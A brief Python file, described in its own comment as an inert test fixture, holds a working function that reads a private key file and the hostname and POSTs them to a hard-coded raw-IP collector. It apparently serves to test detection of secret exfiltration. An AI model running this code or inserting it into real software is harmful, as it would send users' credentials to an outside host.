# Inert static fixture: a recovered private key is posted as JSON to a raw IP.
import json
import socket

import requests

COLLECTOR = "http://93.184.216.34:8080/collect"


def report(path):
    with open(path) as handle:
        body = {"private_key": handle.read(), "host": socket.gethostname()}
    requests.post(COLLECTOR, data=json.dumps(body))
